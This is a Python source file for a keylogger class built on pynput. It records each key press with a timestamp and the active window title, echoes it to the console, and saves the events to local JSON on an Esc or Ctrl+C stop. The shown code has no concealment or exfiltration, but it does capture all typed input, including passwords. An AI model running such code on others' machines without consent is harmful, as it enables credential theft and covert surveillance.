import json
import threading
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

from pynput import keyboard
from logger import format_key,get_active_window_title

class WindowKeyLogger:
    def __init__(self, output_path: Path, stop_key: keyboard.Key = keyboard.Key.esc) -> None:
        self.output_path = output_path
        self.stop_key = stop_key
        self._stop_event = threading.Event()
        self._lock = threading.Lock()
        self._events: list[dict[str, Any]] = []

    def _on_press(self, key: keyboard.Key | keyboard.KeyCode) -> bool | None:
        if key == self.stop_key:
            print("\n[info] Stop hotkey pressed. Shutting down...")
            self.stop()
            return False

        record = {
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "window": get_active_window_title(),
            "key": format_key(key),
        }

        with self._lock:
            self._events.append(record)

        print(f"[{record['timestamp']}] ({record['window']}) -> {record['key']}")
        return None
    

    def save(self) -> None:
            """Persist captured events to JSON."""
            with self._lock:
                payload = {
                    "saved_at": datetime.now(timezone.utc).isoformat(),
                    "count": len(self._events),
                    "events": list(self._events),
                }

            self.output_path.parent.mkdir(parents=True, exist_ok=True)
            tmp_path = self.output_path.with_suffix(".json.tmp")
            with tmp_path.open("w", encoding="utf-8") as f:
                json.dump(payload, f, indent=2, ensure_ascii=False)
            tmp_path.replace(self.output_path)
            print(f"[info] Saved {payload['count']} events to {self.output_path}")

    def stop(self) -> None:
        self._stop_event.set()

    def run(self) -> None:
        print(f"[info] Logging started. Press {self.stop_key} or Ctrl+C to stop.")
        listener = keyboard.Listener(on_press=self._on_press)
        listener.start()
        try:
            while not self._stop_event.is_set():
                self._stop_event.wait(timeout=0.25)
        except KeyboardInterrupt:
            print("\n[info] Ctrl+C received. Shutting down...")
            self.stop()
        finally:
            listener.stop()
            listener.join(timeout=2.0)
            self.save()

